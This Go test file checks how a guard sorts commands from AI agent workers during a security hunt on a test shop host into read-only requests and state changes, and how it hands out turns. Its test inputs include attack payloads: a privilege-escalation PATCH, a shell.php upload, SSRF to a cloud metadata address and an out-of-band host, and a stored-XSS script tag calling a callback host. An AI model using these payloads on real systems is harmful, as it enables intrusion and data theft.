package intercept

import (
	"context"
	"encoding/json"
	"strings"
	"testing"
	"time"
)

func huntMode(t *testing.T) {
	t.Helper()
	SetHuntLeases(true)
	t.Cleanup(func() { SetHuntLeases(false) })
}

// Signing in and asking are free in a hunt; everything else stays a change.
func TestHuntRequestsThatOnlyAsk(t *testing.T) {
	const h = "http://shop.acme.test"
	for command, free := range map[string]bool{
		`curl -s -X POST ` + h + `/api/login -H 'Content-Type: application/json' -d '{"username":"a","password":"b"}'`:                               true,
		`A=$(curl -s "` + h + `/api/login" -d "{\"username\":\"a\"}" | jq -r .token); curl -s ` + h + `/api/users/102 -H "Authorization: Bearer $A"`: true,
		"curl -s " + h + "/oauth/token -d grant_type=password\ncurl -s " + h + "/api/orders/1":                                                       true,
		`curl -s -XPOST ` + h + `/api/v1/auth/refresh`:                                                                                               true,
		`curl -s -X POST ` + h + `/api/sessions -d x=1`:                                                                                              true,
		`curl -s ` + h + `/graphql -d '{"query":"query { me { id } }"}'`:                                                                             true,
		`curl -s ` + h + `/index/_search -d '{"size":1}'`:                                                                                            true,
		`python3 -c 'import requests; r = requests.post("` + h + `/api/login", json={}); print(requests.get("` + h + `/me").text)'`:                  true,

		`curl -s ` + h + `/api/login -d a=1; curl -s -X PATCH ` + h + `/api/users/101 -d '{"role":"admin"}'`:               false,
		`curl -s -X DELETE ` + h + `/api/session`:                                                                          false,
		`curl -s -XDELETE ` + h + `/api/sessions`:                                                                          false,
		`curl -sXPUT ` + h + `/api/session -d role=admin`:                                                                  false,
		`curl -s -X POST ` + h + `/api/orders -H "Referer: ` + h + `/login" -d '{"next":"/login"}'`:                        false,
		`curl -s ` + h + `/graphql -d '{"query":"mutation { pay }"}'`:                                                      false,
		`curl -s -X POST ` + h + `/api/users/101/token`:                                                                    false,
		`curl -s -X POST ` + h + `/api/login/reset -d a=1`:                                                                 false,
		`M=" -X POST"; curl $M ` + h + `/api/login`:                                                                        false,
		`python3 -c 'import requests; requests.post("` + h + `/api/login", json={}); requests.post("` + h + `/api/cart")'`: false,
		`node -e "fetch('` + h + `/api/orders', {method: 'POST'})"`:                                                        false,
		`curl -s -T shell.php ` + h + `/search`:                                                                            true, // a search path, whatever is sent
		`python3 exploit.py --url ` + h + `/api/login --data x`:                                                            false,
	} {
		input, _ := json.Marshal(map[string]string{"command": command})
		if _, changes := ClassifyHTTPAction("Bash", input, "", ""); !changes {
			t.Errorf("without hunt mode %q does not count as a change", command)
		}
		huntMode(t)
		if hosts, changes := ClassifyHTTPAction("Bash", input, "", ""); changes == free || len(hosts) == 0 {
			t.Errorf("in a hunt %q: change = %v, want %v (hosts %v)", command, changes, !free, hosts)
		}
		SetHuntLeases(false)
	}
	huntMode(t)
	if _, changes := ClassifyHTTPAction("login", nil, h+"/api/login", "POST"); changes {
		t.Error("an HTTP tool that signs in counts as a change")
	}
	if _, changes := ClassifyHTTPAction("pay", nil, h+"/api/pay", "POST"); !changes {
		t.Error("an HTTP tool that pays does not count as a change")
	}
}

// A holder that only reads makes room a while after its last change ended.
func TestHuntLeaseEndsAfterTheLastChange(t *testing.T) {
	huntMode(t)
	g := NewStatefulTargetGuard()
	now := time.Unix(1_800_000_000, 0)
	g.SetClock(func() time.Time { return now })
	if ok, _ := g.AcquireMutationLease("1", "h", 7); !ok {
		t.Fatal("no lease")
	}
	step := func(d time.Duration) { now = now.Add(d); g.Heartbeat("1", 7) }
	step(huntLeaseIdle - 5*time.Second)
	if ok, _, _ := g.acquire(t.Context(), "1", []string{"H."}, 7, "call"); !ok {
		t.Fatal("no lease for its holder")
	}
	step(huntLeaseIdle - 5*time.Second)
	g.callEnded(StatefulActor{TaskID: "1", IntentID: 7}, "call", true)
	g.callEnded(StatefulActor{TaskID: "1", IntentID: 8}, "call", true) // not the holder
	step(huntLeaseIdle - 5*time.Second)
	if ok, by := g.AcquireMutationLease("1", "h", 8); ok || by != 7 {
		t.Fatalf("taken over too soon after a change: %v %d", ok, by)
	}
	step(6 * time.Second)
	if st := g.LeaseStatuses("1", "h"); len(st) != 0 { // "stale" would tell the planner to kill the worker
		t.Errorf("status = %+v, want no lease", st)
	}
	if ok, _, _ := g.AcquireMutationLeasesStatus("1", []string{"h"}, 8); !ok {
		t.Error("still held by a worker that only reads")
	}
	SetHuntLeases(false)
	step(5 * time.Minute)
	g.Heartbeat("1", 8)
	if ok, _ := g.AcquireMutationLease("1", "h", 7); ok {
		t.Error("outside a hunt the lease ended although its holder works")
	}
}

// A blocked call waits for its turn, and gives up when its run ends.
func TestHuntCallWaitsForItsTurn(t *testing.T) {
	huntMode(t)
	g := NewStatefulTargetGuard()
	g.RecordBaseline("1", "shop.acme.test")
	g.AcquireMutationLease("1", "shop.acme.test", 7)
	input := json.RawMessage(`{"command":"curl -X POST http://shop.acme.test/api/orders -d a=1"}`)
	ctx := WithStatefulActor(WithStatefulGuard(t.Context(), g), "1", 8)

	short, cancel := context.WithTimeout(ctx, 300*time.Millisecond)
	defer cancel()
	if err := CheckStatefulTool(short, "Bash", input, "", ""); err == nil || !strings.Contains(err.Error(), "held by intent #7") {
		t.Fatalf("err = %v", err)
	}
	time.AfterFunc(300*time.Millisecond, func() { g.ReleaseIntent("1", 7) })
	began := time.Now()
	if err := CheckStatefulTool(ctx, "Bash", input, "", ""); err != nil || time.Since(began) < 250*time.Millisecond {
		t.Fatalf("after %s: %v", time.Since(began), err)
	}
	if st := g.LeaseStatuses("1", ""); len(st) != 1 || st[0].HolderIntentID != 8 {
		t.Errorf("leases = %+v", st)
	}
}

// An address in a payload or in a printed line needs no baseline of its own.
func TestHuntPayloadHostsAreNoTargets(t *testing.T) {
	g := NewStatefulTargetGuard()
	g.RecordBaseline("1", "shop.acme.test")
	ctx := WithStatefulActor(WithStatefulGuard(t.Context(), g), "1", 7)
	check := func(command string) error {
		input, _ := json.Marshal(map[string]string{"command": command})
		return CheckStatefulTool(ctx, "Bash", input, "", "")
	}
	post := ` curl -X POST http://shop.acme.test/api/picture --json '{"url":"http://127.0.0.1/"}'`
	payloads := []string{
		`echo "== url=http://127.0.0.1/help";` + post,
		`echo "== url=http://oob.example.net/x";` + post,
		`python3 -c "import requests; requests.post('http://shop.acme.test/api/picture', json={'url': 'http://169.254.169.254/latest'})"`,
	}
	for _, c := range payloads {
		if err := check(c); err == nil {
			t.Errorf("outside a hunt the rule changed: %s", c)
		}
	}
	huntMode(t)
	for _, c := range payloads {
		if err := check(c); err != nil {
			t.Errorf("%s: %v", c, err)
		}
	}
	if err := check(`curl -X POST http://pay.acme.test/api/orders -d a=1`); err == nil || !strings.Contains(err.Error(), "baseline required for host pay.acme.test") {
		t.Errorf("a change on a host nobody has read: %v", err)
	}
}

// Workers with different test accounts change things at the same time; those that
// share one take turns.
func TestHuntTurnsArePerAccount(t *testing.T) {
	huntMode(t)
	g := NewStatefulTargetGuard()
	g.RecordBaseline("1", "shop.acme.test")
	run := func(intent int64, accounts ...string) context.Context {
		return WithStatefulAccounts(WithStatefulActor(WithStatefulGuard(t.Context(), g), "1", intent), accounts, nil, nil)
	}
	input := json.RawMessage(`{"command":"curl -X POST http://shop.acme.test/api/orders -d a=1"}`)
	change := func(ctx context.Context) error {
		short, cancel := context.WithTimeout(ctx, 300*time.Millisecond)
		defer cancel()
		return CheckStatefulTool(short, "Bash", input, "", "")
	}
	maya, tomas, both := run(7, "maya"), run(8, "tomas"), run(9, "maya", "tomas")
	if err := change(maya); err != nil {
		t.Fatal(err)
	}
	if err := change(tomas); err != nil {
		t.Fatalf("another account had to wait: %v", err)
	}
	if err := change(both); err == nil || !strings.Contains(err.Error(), "shop.acme.test as maya is held by intent #7") {
		t.Fatalf("a run that shares an account: %v", err)
	}
	if st := g.LeaseStatuses("1", "shop.acme.test"); len(st) != 2 {
		t.Errorf("leases on the host = %+v, want 2", st)
	}
	if res := g.WaitForMutationLease(both, "1", "shop.acme.test", 9, 300*time.Millisecond, 0); res.Acquired || res.HolderIntentID == 0 {
		t.Errorf("wait_for_lease gave the turn away: %+v", res)
	}
	g.ReleaseIntent("1", 7)
	g.ReleaseIntent("1", 8)
	if res := g.WaitForMutationLease(both, "1", "shop.acme.test", 9, 300*time.Millisecond, 0); !res.Acquired || res.HolderIntentID != 9 {
		t.Errorf("wait_for_lease on a free host: %+v", res)
	}
	if err := change(maya); err == nil {
		t.Error("the run that waited does not hold the account")
	}
}

// A run that works with accounts nobody has named yet holds the whole host: it takes
// turns with the runs of every account there. The account it saves or signs in to is
// its own from then on.
func TestHuntTurnsOfAnAccountMadeDuringTheRun(t *testing.T) {
	huntMode(t)
	g := NewStatefulTargetGuard()
	now := time.Unix(1_800_000_000, 0)
	g.SetClock(func() time.Time { return now })
	g.RecordBaseline("1", "shop.acme.test")
	known := func(text string) []string {
		if strings.Contains(text, "tomas@acme.test") {
			return []string{"tomas@acme.test"}
		}
		return nil
	}
	run := func(intent int64, accounts ...string) context.Context {
		return WithStatefulAccounts(WithStatefulActor(WithStatefulGuard(t.Context(), g), "1", intent), accounts, known, nil)
	}
	bash := func(ctx context.Context, command string) error {
		short, cancel := context.WithTimeout(ctx, 20*time.Millisecond)
		defer cancel()
		input, _ := json.Marshal(map[string]string{"command": command})
		err := CheckStatefulTool(short, "Bash", input, "", "")
		if err == nil {
			RecordStatefulReadOnly(ctx, "Bash", input, "", "")
		}
		return err
	}
	const change = `curl -X POST https://shop.acme.test/api/me -d name=x`
	first, maya, tomas := run(1), run(2, "maya@acme.test"), run(3, "tomas@acme.test")

	if err := bash(first, change); err != nil {
		t.Fatal(err)
	}
	if err := bash(maya, change); err == nil || !strings.Contains(err.Error(), "shop.acme.test is held by intent #1") {
		t.Errorf("an account of a host that another run holds: %v", err)
	}
	now = now.Add(huntLeaseIdle)
	if err := bash(maya, change); err != nil {
		t.Fatal(err)
	}
	if err := bash(first, change); err == nil || !strings.Contains(err.Error(), "as maya@acme.test is held by intent #2") {
		t.Errorf("a host with an account that another run holds: %v", err)
	}
	g.ReleaseIntent("1", 2)

	SavedAccount(first, "session:Maya@acme.test")
	now = now.Add(huntLeaseIdle)
	if err := bash(first, change); err != nil {
		t.Fatal(err)
	}
	if err := bash(maya, change); err == nil {
		t.Error("two runs change the account that one of them has just saved")
	}
	if err := bash(tomas, change); err != nil {
		t.Errorf("another account had to wait: %v", err)
	}

	// Asking is free, but from now on the first run works as tomas too.
	if err := bash(first, "curl -s https://shop.acme.test/search -d q=tomas@acme.test"); err != nil {
		t.Fatal(err)
	}
	if err := bash(first, change); err != nil {
		t.Errorf("a search signed the run in: %v", err)
	}
	if err := bash(first, "curl -s https://shop.acme.test/api/login -d 'user=x'\ncurl -s https://shop.acme.test/api/login -d login=\\\ntomas@acme.test"); err != nil {
		t.Fatal(err)
	}
	if err := bash(first, change); err == nil || !strings.Contains(err.Error(), "as tomas@acme.test is held by intent #3") {
		t.Errorf("a run changes an account it signed in to while another run holds it: %v", err)
	}
}

// A changing call keeps the turn as long as it runs, up to the time limit of the
// lease, and no longer, however it ends.
func TestHuntTurnLastsAsLongAsTheCall(t *testing.T) {
	huntMode(t)
	loop := json.RawMessage(`{"command":"for i in $(seq 200); do curl -s -X POST http://shop.acme.test/api/cart -d q=$i; sleep 1; done"}`)
	clear := json.RawMessage(`{"command":"curl -X POST http://shop.acme.test/api/cart/clear -d a=1"}`)
	for name, c := range map[string]struct {
		end  func(ctx context.Context, g *StatefulTargetGuard)
		runs time.Duration
		free bool
	}{
		"it still runs":           {nil, huntLeaseIdle + time.Second, false},
		"it hangs":                {nil, DefaultStatefulLeaseTTL, true},
		"it ended just now":       {func(ctx context.Context, _ *StatefulTargetGuard) { RecordStatefulReadOnly(ctx, "Bash", loop, "", "") }, time.Minute, false},
		"it failed or was denied": {func(ctx context.Context, _ *StatefulTargetGuard) { EndStatefulCall(ctx, "Bash", loop, "") }, time.Minute, true},
		"another call failed":     {func(ctx context.Context, _ *StatefulTargetGuard) { EndStatefulCall(ctx, "Bash", clear, "") }, time.Minute, false},
		"its run ended":           {func(_ context.Context, g *StatefulTargetGuard) { g.ReleaseIntent("1", 7) }, time.Second, true},
	} {
		g := NewStatefulTargetGuard()
		now := time.Unix(1_800_000_000, 0)
		g.SetClock(func() time.Time { return now })
		g.RecordBaseline("1", "shop.acme.test")
		run := func(intent int64) context.Context {
			return WithStatefulAccounts(WithStatefulActor(WithStatefulGuard(t.Context(), g), "1", intent), []string{"maya"}, nil, nil)
		}
		worker := run(7)
		if err := CheckStatefulTool(worker, "Bash", loop, "", ""); err != nil {
			t.Fatal(err)
		}
		now = now.Add(c.runs)
		g.Heartbeat("1", 7)
		if c.end != nil {
			c.end(worker, g)
		}
		short, cancel := context.WithTimeout(run(8), 20*time.Millisecond)
		if err := CheckStatefulTool(short, "Bash", clear, "", ""); (err == nil) != c.free {
			t.Errorf("%s: %v, want free=%v", name, err, c.free)
		}
		cancel()
	}
}

// A call that waited for its turn while its run ended gets none: nobody would give
// it back.
func TestHuntNoTurnAfterTheRun(t *testing.T) {
	huntMode(t)
	g := NewStatefulTargetGuard()
	g.RecordBaseline("1", "shop.acme.test")
	ctx, cancel := context.WithCancel(WithStatefulActor(WithStatefulGuard(t.Context(), g), "1", 7))
	cancel()
	if err := CheckStatefulTool(ctx, "Bash", json.RawMessage(`{"command":"curl -X POST http://shop.acme.test/x -d a=1"}`), "", ""); err == nil || !strings.Contains(err.Error(), "ended") {
		t.Errorf("err = %v", err)
	}
	if st := g.LeaseStatuses("1", ""); len(st) != 0 {
		t.Errorf("leases = %+v", st)
	}
}

// A callback address in a body is no host the command changes: the check names the
// target, not AutoAR, which the scope guard keeps closed.
func TestCallbackAddressNeedsNoBaseline(t *testing.T) {
	SetHuntLeases(true)
	SetCallbackHost(func() string { return "autoar.example.com" })
	t.Cleanup(func() { SetHuntLeases(false); SetCallbackHost(nil) })
	ctx := WithStatefulActor(WithStatefulGuard(context.Background(), NewStatefulTargetGuard()), "1", 10)
	const script = `<script src="https://autoar.example.com/c/abcdefghijklmnopqrstuvwx.js"></script>`
	for name, cmd := range map[string]string{
		"a file":   "cat > b.json <<'EOF'\n{\"text\":\"" + strings.ReplaceAll(script, `"`, `\"`) + "\"}\nEOF\ncurl -X POST http://%s/api/notes --data-binary @b.json",
		"a script": `python3 -c "import requests; requests.post('http://%s/api/notes', json={'text': '` + strings.ReplaceAll(script, `"`, "") + `'})"`,
	} {
		host := strings.ReplaceAll(name, " ", "-") + ".shop.example"
		post := toolInput(t, map[string]string{"command": strings.ReplaceAll(cmd, "%s", host)})
		if err := CheckStatefulTool(ctx, "Bash", post, "", ""); err == nil || !strings.Contains(err.Error(), "required for host "+host+":") {
			t.Errorf("%s before the first read: %v", name, err)
		}
		RecordStatefulReadOnly(ctx, "Bash", toolInput(t, map[string]string{"command": "curl http://" + host + "/"}), "", "")
		if err := CheckStatefulTool(ctx, "Bash", post, "", ""); err != nil {
			t.Errorf("%s: %v", name, err)
		}
	}
}
